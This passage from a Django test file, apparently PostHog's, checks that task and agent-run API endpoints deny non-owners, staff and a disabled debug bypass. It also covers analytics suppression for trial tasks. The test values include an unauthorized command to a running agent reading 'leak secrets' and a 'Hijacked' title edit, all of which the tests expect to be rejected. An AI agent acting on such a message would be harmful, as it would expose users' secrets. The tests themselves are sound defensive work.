                f"{detail}runs/",
                f"{detail}artifacts/",
                run_detail,
                f"{run_detail}logs/",
                f"{run_detail}session_logs/",
                f"{run_detail}artifacts/presign/",
                f"{run_detail}artifacts/synthetic-artifact/download/",
                f"{run_detail}living_artifacts/",
                f"{run_detail}stream_token/",
                f"{run_detail}connection_token/",
            ):
                with self.subTest(path=path):
                    assert client.get(path).status_code == status.HTTP_404_NOT_FOUND
            response = client.post(
                f"{run_detail}artifacts/download/", {"storage_path": "synthetic-artifact.txt"}, format="json"
            )
            assert response.status_code == status.HTTP_404_NOT_FOUND
            read.assert_not_called()
            presign.assert_not_called()
        assert client.patch(detail, {"title": "Changed"}, format="json").status_code == status.HTTP_404_NOT_FOUND
        assert client.patch(run_detail, {"status": "failed"}, format="json").status_code == status.HTTP_404_NOT_FOUND
        assert client.post(f"{detail}run/", {}, format="json").status_code == status.HTTP_404_NOT_FOUND
        assert client.post(f"{run_detail}cancel/", {}, format="json").status_code == status.HTTP_404_NOT_FOUND
        task.refresh_from_db()
        assert task.title == "Saved scout result"

    def test_own_sandbox_and_operator_can_read_trial_without_exposing_private_state(self) -> None:
        task, run = self.trial_tasks[0], self.trial_runs[0]
        agent = self._sandbox_oauth_client(task.id, internal_scope=True)
        base = f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/"
        for client in (agent, self.client):
            response = client.get(base)
            assert response.status_code == status.HTTP_200_OK
            assert response["X-PostHog-Suppress-Analytics"] == "true"
            assert "scout_trial" not in response.json()["state"]
            assert "scout_trial_private" not in response.json()["state"]
            with patch.object(tasks_facade, "read_task_run_logs", return_value=""):
                assert client.get(f"{base}logs/").status_code == status.HTTP_200_OK
                assert client.get(f"{base}session_logs/").status_code == status.HTTP_200_OK

    def test_list_capture_policy_only_marks_pages_containing_trial_tasks(self) -> None:
        base = "/api/projects/@current/tasks/"
        mixed = self.client.get(base)
        assert mixed.status_code == status.HTTP_200_OK
        assert any(row["id"] == str(self.trial_tasks[0].id) for row in mixed.json()["results"])
        assert mixed["X-PostHog-Suppress-Analytics"] == "true"

        ordinary = self.client.get(base, {"origin_product": Task.OriginProduct.USER_CREATED})
        assert ordinary.status_code == status.HTTP_200_OK
        assert ordinary.json()["results"]
        assert "X-PostHog-Suppress-Analytics" not in ordinary

    @parameterized.expand([("ordinary", False, False), ("private", True, False), ("sibling", True, True)])
    def test_log_read_exception_capture_uses_verified_task(self, _name: str, is_trial: bool, sandbox: bool) -> None:
        task = self.trial_tasks[0] if is_trial else self.ordinary_task
        run = self.trial_runs[0] if is_trial else TaskRun.objects.create(team=self.team, task=task)
        reader = self._sandbox_oauth_client(self.ordinary_task.id, internal_scope=True) if sandbox else self.client
        captures: list[str | None] = []
        exception_handler = APIView().get_exception_handler()

        def capture_error(error: Exception, context: dict[str, Any]) -> Response | None:
            captures.append(posthoganalytics.capture_exception(error, distinct_id="synthetic"))
            return exception_handler(error, context)

        with patch.multiple(
            posthoganalytics,
            default_client=None,
            disabled=False,
            send=False,
            enable_local_evaluation=False,
            enable_exception_autocapture=False,
            log_captured_exceptions=False,
            before_send=filter_scout_experiment_capture,
        ):
            sdk = posthoganalytics.setup()
            try:
                with (
                    patch.object(
                        tasks_facade, "read_task_run_logs", side_effect=APIException("Synthetic read failure")
                    ) as read,
                    patch(
                        "products.tasks.backend.presentation.views.api.TaskRunViewSet.get_exception_handler",
                        return_value=capture_error,
                    ),
                ):
                    response = reader.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/session_logs/")
                assert response.status_code == (
                    status.HTTP_404_NOT_FOUND if sandbox else status.HTTP_500_INTERNAL_SERVER_ERROR
                )
                assert read.call_count == (0 if sandbox else 1)
                assert (response.get("X-PostHog-Suppress-Analytics") == "true") == is_trial
                assert len(captures) == 1
                assert (captures[0] is None) == is_trial
                assert get_query_tags().is_scout_experiment is not True
            finally:
                sdk.shutdown()


class TestTaskCreatorScoping(BaseTaskAPITest):
    @parameterized.expand([("runs",), ("living_artifacts",)])
    def test_readable_task_run_metadata_does_not_require_control(self, endpoint: str) -> None:
        task = Task.objects.create(
            team=self.team,
            created_by=self.create_organization_user("experiment-owner"),
            title="Experiment follow-up",
            description="Review experiment results",
            origin_product=Task.OriginProduct.EXPERIMENTS,
        )
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.COMPLETED)
        path = f"/api/projects/@current/tasks/{task.id}/runs/"
        if endpoint == "living_artifacts":
            path += f"{run.id}/living_artifacts/"

        response = self.client.options(path)

        assert response.status_code == status.HTTP_200_OK

    def _create_legacy_task(self, title: str = "Legacy") -> Task:
        return Task.objects.create(
            team=self.team,
            created_by=None,
            title=title,
            description="Legacy unowned",
            origin_product=Task.OriginProduct.USER_CREATED,
        )

    def test_list_excludes_other_user_tasks_but_includes_legacy_unowned(self):
        other_user = self.create_organization_user("victim")
        self.create_task("Mine", created_by=self.user)
        self.create_task("Theirs", created_by=other_user)
        self._create_legacy_task("Legacy")

        response = self.client.get("/api/projects/@current/tasks/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        titles = sorted(task["title"] for task in response.json()["results"])
        self.assertEqual(titles, ["Legacy", "Mine"])

    def test_retrieve_other_user_task_returns_404(self):
        other_user = self.create_organization_user("victim")
        task = self.create_task(created_by=other_user)

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    def test_retrieve_legacy_unowned_task_is_visible(self):
        task = self._create_legacy_task()

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

    def test_retrieve_includes_passive_slack_thread_references(self):
        task = self.create_task()
        task.state = {
            "slack_thread_references": [
                {
                    "channel": "C123",
                    "thread_ts": "1234.5678",
                    "created_at": "2026-08-09T10:00:00+00:00",
                }
            ]
        }
        task.save(update_fields=["state"])

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(
            response.json()["slack_thread_references"],
            [
                {
                    "url": "https://slack.com/archives/C123/p12345678",
                    "channel": "C123",
                    "created_at": "2026-08-09T10:00:00+00:00",
                }
            ],
        )

    def test_passive_slack_thread_references_keep_latest_thirty(self):
        task = self.create_task()

        for index in range(31):
            tasks_facade.attach_slack_thread_reference(
                task_id=task.id,
                team_id=self.team.id,
                slack_workspace_id="T123",
                channel="C123",
                thread_ts=f"{index}.000",
                shared_by_slack_user_id="U123",
            )

        task.refresh_from_db()
        references = (task.state or {}).get("slack_thread_references")
        assert isinstance(references, list)
        self.assertEqual(len(references), 30)
        self.assertEqual(references[0]["thread_ts"], "1.000")
        self.assertEqual(references[-1]["thread_ts"], "30.000")

    def test_retrieve_signal_report_task_owned_by_another_user_is_visible(self):
        # Signals-generated tasks are team-scoped artifacts; the pipeline picks
        # a system user as `created_by` purely to mint an OAuth token. Any team
        # member must be able to retrieve them by ID.
        other_user = self.create_organization_user("signal-owner")
        task = Task.objects.create(
            team=self.team,
            created_by=other_user,
            title="Signal Report Task",
            description="Generated by signals",
            origin_product=Task.OriginProduct.SIGNAL_REPORT,
            internal=True,
        )

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["id"], str(task.id))

    def test_retrieve_signals_chat_task_owned_by_another_user_returns_404(self):
        other_user = self.create_organization_user("chat-owner")
        task = Task.objects.create(
            team=self.team,
            created_by=other_user,
            title="Scout chat",
            description="How is my scout fleet performing?",
            origin_product=Task.OriginProduct.SIGNALS_CHAT,
        )

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    def test_only_creator_can_create_run_for_signals_chat_task(self):
        other_user = self.create_organization_user("chat-owner")
        task = Task.objects.create(
            team=self.team,
            created_by=other_user,
            title="Scout chat",
            description="How is my scout fleet performing?",
            origin_product=Task.OriginProduct.SIGNALS_CHAT,
        )

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/",
            {"environment": "cloud"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

        self.client.force_authenticate(other_user)
        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/",
            {"environment": "cloud"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_201_CREATED)

    def test_list_signal_report_tasks_hidden_by_default(self):
        # Signal-report tasks are always created with internal=True, so the
        # default list still hides them. The retrieve-by-ID path (and the
        # `?internal=true` / `?internal=all` filters) is how they're surfaced.
        other_user = self.create_organization_user("signal-owner")
        signal_task = Task.objects.create(
            team=self.team,
            created_by=other_user,
            title="Signal Report Task",
            description="Generated by signals",
            origin_product=Task.OriginProduct.SIGNAL_REPORT,
            internal=True,
        )
        mine = self.create_task("Mine", created_by=self.user)

        response = self.client.get("/api/projects/@current/tasks/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        ids = {t["id"] for t in response.json()["results"]}
        self.assertIn(str(mine.id), ids)
        self.assertNotIn(str(signal_task.id), ids)

    def test_list_signals_scout_tasks_owned_by_another_user(self):
        # Signals scout task runs are team-scoped, but created under the user
        # resolved from the team's GitHub integration so the sandbox can mint
        # OAuth tokens. They should still show in the shared Tasks list.
        other_user = self.create_organization_user("scout-owner")
        scout_task = Task.objects.create(
            team=self.team,
            created_by=other_user,
            title="Signals Scout Task",
            description="Generated by Signals scout",
            origin_product=Task.OriginProduct.SIGNALS_SCOUT,
        )
        mine = self.create_task("Mine", created_by=self.user)

        response = self.client.get("/api/projects/@current/tasks/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        ids = {t["id"] for t in response.json()["results"]}
        self.assertIn(str(mine.id), ids)
        self.assertIn(str(scout_task.id), ids)

    def test_list_onboarding_tasks_owned_by_another_user(self):
        # Onboarding tasks are the shared getting-started task: team-scoped, so they show
        # in everyone's Tasks list regardless of which user the task was created under.
        other_user = self.create_organization_user("onboarding-owner")
        onboarding_task = Task.objects.create(
            team=self.team,
            created_by=other_user,
            title="Onboarding Task",
            description="Getting started",
            origin_product=Task.OriginProduct.ONBOARDING,
        )
        mine = self.create_task("Mine", created_by=self.user)

        response = self.client.get("/api/projects/@current/tasks/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        ids = {t["id"] for t in response.json()["results"]}
        self.assertIn(str(mine.id), ids)
        self.assertIn(str(onboarding_task.id), ids)

    def test_retrieve_signals_scout_task_owned_by_another_user_is_visible(self):
        other_user = self.create_organization_user("scout-owner")
        task = Task.objects.create(
            team=self.team,
            created_by=other_user,
            title="Signals Scout Task",
            description="Generated by Signals scout",
            origin_product=Task.OriginProduct.SIGNALS_SCOUT,
        )

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["id"], str(task.id))

    def test_retrieve_hogdesk_task_owned_by_another_user_is_visible(self):
        # HogDesk Code threads are pinned to a support ticket via a shared ticket
        # tag; any agent opening the ticket must be able to load the same task.
        other_user = self.create_organization_user("hogdesk-owner")
        task = Task.objects.create(
            team=self.team,
            created_by=other_user,
            title="HogDesk Task",
            description="Started from a support ticket",
            origin_product=Task.OriginProduct.HOGDESK,
        )

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["id"], str(task.id))

    def test_list_runs_hogdesk_task_owned_by_another_user_succeeds(self):
        other_user = self.create_organization_user("hogdesk-owner")
        task = Task.objects.create(
            team=self.team,
            created_by=other_user,
            title="HogDesk Task",
            description="Started from a support ticket",
            origin_product=Task.OriginProduct.HOGDESK,
        )
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.COMPLETED)

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        ids = {r["id"] for r in response.json()["results"]}
        self.assertEqual(ids, {str(run.id)})

    def test_retrieve_experiments_task_owned_by_another_user_is_visible(self):
        # Flag-cleanup tasks are surfaced on the (team-visible) experiment, so any
        # team member must be able to open them, not just whoever ended the experiment.
        other_user = self.create_organization_user("experiment-ender")
        task = Task.objects.create(
            team=self.team,
            created_by=other_user,
            title="Clean up feature flag my-experiment-flag",
            description="Opened on experiment end",
            origin_product=Task.OriginProduct.EXPERIMENTS,
        )

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["id"], str(task.id))

    def test_update_experiments_task_owned_by_another_user_returns_404(self):
        # Experiments tasks are team-readable but stay creator-driven: runs execute
        # with the creator's credentials, so teammates must not be able to edit,
        # run, or command them.
        other_user = self.create_organization_user("experiment-ender")
        task = Task.objects.create(
            team=self.team,
            created_by=other_user,
            title="Clean up feature flag my-experiment-flag",
            description="Opened on experiment end",
            origin_product=Task.OriginProduct.EXPERIMENTS,
        )

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/",
            {"title": "Hijacked"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)
        task.refresh_from_db()
        self.assertEqual(task.title, "Clean up feature flag my-experiment-flag")

    def test_retrieve_other_user_non_signal_internal_task_returns_404(self):
        # Non-signal internal tasks created by another user remain private.
        other_user = self.create_organization_user("victim")
        task = Task.objects.create(
            team=self.team,
            created_by=other_user,
            title="Their internal",
            description="",
            origin_product=Task.OriginProduct.USER_CREATED,
            internal=True,
        )

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    def test_list_runs_signal_report_task_owned_by_another_user_succeeds(self):
        other_user = self.create_organization_user("signal-owner")
        task = Task.objects.create(
            team=self.team,
            created_by=other_user,
            title="Signal Report Task",
            description="Generated by signals",
            origin_product=Task.OriginProduct.SIGNAL_REPORT,
            internal=True,
        )
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.COMPLETED)

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        ids = {r["id"] for r in response.json()["results"]}
        self.assertEqual(ids, {str(run.id)})

    def test_list_runs_signals_scout_task_owned_by_another_user_succeeds(self):
        other_user = self.create_organization_user("scout-owner")
        task = Task.objects.create(
            team=self.team,
            created_by=other_user,
            title="Signals Scout Task",
            description="Generated by Signals scout",
            origin_product=Task.OriginProduct.SIGNALS_SCOUT,
        )
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.COMPLETED)

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        ids = {r["id"] for r in response.json()["results"]}
        self.assertEqual(ids, {str(run.id)})

    def test_retrieve_run_signal_report_task_owned_by_another_user_succeeds(self):
        other_user = self.create_organization_user("signal-owner")
        task = Task.objects.create(
            team=self.team,
            created_by=other_user,
            title="Signal Report Task",
            description="Generated by signals",
            origin_product=Task.OriginProduct.SIGNAL_REPORT,
            internal=True,
        )
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["id"], str(run.id))

    def test_repositories_excludes_other_user_repos(self):
        other_user = self.create_organization_user("victim")
        mine = self.create_task("Mine", created_by=self.user)
        mine.repository = "me/repo"
        mine.save(update_fields=["repository"])
        theirs = self.create_task("Theirs", created_by=other_user)
        theirs.repository = "victim/secret"
        theirs.save(update_fields=["repository"])

        response = self.client.get("/api/projects/@current/tasks/repositories/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["repositories"], ["me/repo"])

    def test_summaries_excludes_other_user_tasks(self):
        other_user = self.create_organization_user("victim")
        mine = self.create_task("Mine", created_by=self.user)
        theirs = self.create_task("Theirs", created_by=other_user)

        response = self.client.post(
            "/api/projects/@current/tasks/summaries/",
            {"ids": [str(mine.id), str(theirs.id)]},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        ids = sorted(item["id"] for item in response.json()["results"])
        self.assertEqual(ids, [str(mine.id)])

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_other_user_task_returns_404(self, mock_workflow):
        other_user = self.create_organization_user("victim")
        task = self.create_task(created_by=other_user)

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/run/")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)
        self.assertFalse(TaskRun.objects.filter(task=task).exists())
        mock_workflow.assert_not_called()

    def test_update_other_user_task_returns_404(self):
        other_user = self.create_organization_user("victim")
        task = self.create_task(created_by=other_user, title="Original")

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/",
            {"title": "Hijacked"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)
        task.refresh_from_db()
        self.assertEqual(task.title, "Original")

    def test_delete_other_user_task_returns_404(self):
        other_user = self.create_organization_user("victim")
        task = self.create_task(created_by=other_user)

        response = self.client.delete(f"/api/projects/@current/tasks/{task.id}/")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)
        task.refresh_from_db()
        self.assertFalse(task.deleted)

    def test_staged_artifacts_prepare_upload_other_user_task_returns_404(self):
        other_user = self.create_organization_user("victim")
        task = self.create_task(created_by=other_user)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/staged_artifacts/prepare_upload/",
            {"artifacts": [{"name": "x.txt", "type": "user_attachment", "size": 1}]},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    def test_list_runs_for_other_user_task_returns_404(self):
        other_user = self.create_organization_user("victim")
        task = self.create_task(created_by=other_user)
        TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.COMPLETED)

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    def test_create_run_for_other_user_task_returns_404(self):
        other_user = self.create_organization_user("victim")
        task = self.create_task(created_by=other_user)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/",
            {"environment": "cloud"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)
        self.assertFalse(TaskRun.objects.filter(task=task).exists())

    def test_command_on_other_user_run_returns_404(self):
        other_user = self.create_organization_user("victim")
        task = self.create_task(created_by=other_user)
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/command/",
            {"jsonrpc": "2.0", "method": "user_message", "params": {"content": "leak secrets"}},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    def test_set_output_on_other_user_run_returns_404(self):
        other_user = self.create_organization_user("victim")
        task = self.create_task(created_by=other_user)
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/set_output/",
            {"output": {"pr_url": "https://example.com/hijack"}},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    def test_connection_token_on_other_user_run_returns_404(self):
        other_user = self.create_organization_user("victim")
        task = self.create_task(created_by=other_user)
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.get(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/connection_token/",
        )
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)


@override_settings(CLOUD_DEPLOYMENT="US")
class TestTaskVisibilityProductionDebugGuard(BaseTaskAPITest):
    def setUp(self):
        super().setUp()
        # Make the former production debug-team predicate pass. The local-only guard must still deny access.
        self._bypass_patch = patch(
            "products.tasks.backend.presentation.views.api._is_internal_debug_team",
            side_effect=lambda team_id: team_id == self.team.id and settings.CLOUD_DEPLOYMENT == "US",
        )
        self._bypass_patch.start()

    def tearDown(self):
        self._bypass_patch.stop()
        super().tearDown()

    def test_retrieve_other_user_task_with_ph_debug_returns_404(self):
        other_user = self.create_organization_user("teammate")
        task = self.create_task(created_by=other_user)

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/?ph_debug=true")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    def test_retrieve_other_user_task_without_ph_debug_still_404s(self):
        other_user = self.create_organization_user("teammate")
        task = self.create_task(created_by=other_user)

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    def test_list_still_excludes_other_user_tasks(self):
        other_user = self.create_organization_user("teammate")
        mine = self.create_task("Mine", created_by=self.user)
        theirs = self.create_task("Theirs", created_by=other_user)

        response = self.client.get("/api/projects/@current/tasks/?ph_debug=true")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        ids = {item["id"] for item in response.json()["results"]}
        assert str(mine.id) in ids
        assert str(theirs.id) not in ids

    def test_repositories_still_excludes_other_user_repos(self):
        other_user = self.create_organization_user("teammate")
        theirs = self.create_task("Theirs", created_by=other_user)
        theirs.repository = "team/repo"
        theirs.save(update_fields=["repository"])

        response = self.client.get("/api/projects/@current/tasks/repositories/?ph_debug=true")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["repositories"], [])

    def test_list_runs_for_other_user_task_with_ph_debug_returns_404(self):
        other_user = self.create_organization_user("teammate")
        task = self.create_task(created_by=other_user)
        TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/?ph_debug=true")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    def test_list_runs_for_other_user_task_without_ph_debug_still_404s(self):
        other_user = self.create_organization_user("teammate")
        task = self.create_task(created_by=other_user)
        TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    def test_retrieve_other_user_run_with_ph_debug_returns_404(self):
        other_user = self.create_organization_user("teammate")
        task = self.create_task(created_by=other_user)
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/?ph_debug=true")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    def test_connection_token_on_other_user_run_still_404s_with_ph_debug(self):
        # connection_token is a GET but mints a write-capable sandbox JWT — the
        # read-only debug bypass must NOT expose it for another user's run.
        other_user = self.create_organization_user("teammate")
        task = self.create_task(created_by=other_user)
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.get(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/connection_token/?ph_debug=true"
        )
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_write_action_on_other_user_task_still_returns_404(self, _mock_workflow):
        # POST /tasks/<id>/run/ is a write — bypass must NOT fire even when the
        # `?ph_debug=true` opt-in is set; that param is read-only.
        other_user = self.create_organization_user("teammate")
        task = self.create_task(created_by=other_user)

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/run/?ph_debug=true")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    def test_create_run_on_other_user_task_still_returns_404(self):
        # POST /tasks/<id>/runs/ is a write — bypass must NOT fire even with the
        # opt-in.
        other_user = self.create_organization_user("teammate")
        task = self.create_task(created_by=other_user)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/?ph_debug=true",
            {"environment": "cloud"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)


class TestTaskStaffVisibilityGuard(BaseTaskAPITest):
    def setUp(self):
        super().setUp()
        # Make the authenticated requester staff while the task belongs to another project member.
        self.user.is_staff = True
        self.user.save(update_fields=["is_staff"])
        self.other_user = self.create_organization_user("teammate")

    def test_staff_all_team_tasks_filter_excludes_other_user_tasks(self):
        theirs = self.create_task("Theirs", created_by=self.other_user)

        response = self.client.get("/api/projects/@current/tasks/?all_team_tasks=true")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        ids = {item["id"] for item in response.json()["results"]}
        assert str(theirs.id) not in ids

    def test_staff_list_without_filter_still_excludes_other_user_tasks(self):
        theirs = self.create_task("Theirs", created_by=self.other_user)

        response = self.client.get("/api/projects/@current/tasks/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        ids = {item["id"] for item in response.json()["results"]}
        assert str(theirs.id) not in ids

    def test_non_staff_all_team_tasks_filter_is_ignored(self):
        self.user.is_staff = False
        self.user.save(update_fields=["is_staff"])
        theirs = self.create_task("Theirs", created_by=self.other_user)

        response = self.client.get("/api/projects/@current/tasks/?all_team_tasks=true")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        ids = {item["id"] for item in response.json()["results"]}
        assert str(theirs.id) not in ids

    def test_staff_retrieve_other_user_task_returns_404(self):
        task = self.create_task(created_by=self.other_user)

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    def test_non_staff_retrieve_other_user_task_still_404s(self):
        self.user.is_staff = False
        self.user.save(update_fields=["is_staff"])
        task = self.create_task(created_by=self.other_user)

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    def test_staff_list_runs_for_other_user_task_returns_404(self):
        task = self.create_task(created_by=self.other_user)
        TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    def test_staff_cannot_list_other_user_living_artifacts(self):
        task = self.create_task(created_by=self.other_user)
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/living_artifacts/")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_staff_write_on_other_user_task_still_404s(self, _mock_workflow):
        task = self.create_task(created_by=self.other_user)

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/run/")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)


class TestTaskVisibilityInternalDebugRegionGate(BaseTaskAPITest):
    def setUp(self):
        super().setUp()
        # Make the former debug-team predicate depend only on the deployment under test.
        self._bypass_patch = patch(
            "products.tasks.backend.presentation.views.api._is_internal_debug_team",
            side_effect=lambda team_id: team_id == self.team.id and settings.CLOUD_DEPLOYMENT == "US",
        )
        self._bypass_patch.start()

    def tearDown(self):
        self._bypass_patch.stop()
        super().tearDown()

    @parameterized.expand(
        [
            ("eu_prod", "EU"),
            ("self_hosted_or_dev", None),
        ]
    )
    def test_retrieve_other_user_task_still_blocked_off_us(self, _name: str, deployment: str | None) -> None:
        # Sending the FE opt-in must NOT unlock the bypass off-US: the deployment
        # guard fires before the param is even considered.
        other_user = self.create_organization_user("teammate")
        task = self.create_task(created_by=other_user)

        with override_settings(CLOUD_DEPLOYMENT=deployment):
            response = self.client.get(f"/api/projects/@current/tasks/{task.id}/?ph_debug=true")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    @parameterized.expand(
        [
            ("eu_prod", "EU"),
            ("self_hosted_or_dev", None),
        ]
    )
    def test_slack_thread_context_403_off_us(self, _name: str, deployment: str | None) -> None:
        with override_settings(CLOUD_DEPLOYMENT=deployment):
            response = self.client.get(
                f"/api/projects/{self.team.id}/tasks/slack_thread_context/"
                "?url=https%3A%2F%2Fposthog.slack.com%2Farchives%2FC0%2Fp1779956938619299"
            )
        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)


class TestTaskAPI(BaseTaskAPITest):
    @patch("products.tasks.backend.presentation.views.api.get_task_usage")
    def test_usage_returns_task_cost_breakdown(self, mock_get_task_usage: MagicMock) -> None:
        task = self.create_task()
        mock_get_task_usage.return_value = TaskUsage(
            token_cost_usd=Decimal("12.34"),
            compute_cost_usd=Decimal("0.56"),
        )

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/usage/")

        assert response.status_code == status.HTTP_200_OK
        assert response.json() == {
            "token_cost_usd": 12.34,
            "compute_cost_usd": 0.56,
            "total_cost_usd": 12.9,
        }

    @patch("products.tasks.backend.presentation.views.api.get_task_usage")
    def test_usage_returns_bad_gateway_when_token_usage_is_unavailable(self, mock_get_task_usage: MagicMock) -> None:
        task = self.create_task()
        mock_get_task_usage.side_effect = TaskTokenUsageUnavailable()

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/usage/")

        assert response.status_code == status.HTTP_502_BAD_GATEWAY
        body = response.json()
        assert body["detail"] == "Task usage is temporarily unavailable."
        assert body["code"] == "task_usage_upstream_unavailable"

    @parameterized.expand(
        [
            ("desktop", ARRAY_APP_CLIENT_ID_DEV, None, TaskClientProvenance.POSTHOG_DESKTOP),
            ("mobile", POSTHOG_DESKTOP_MOBILE_APP_CLIENT_ID_US, None, TaskClientProvenance.POSTHOG_MOBILE),
            (
                "web",
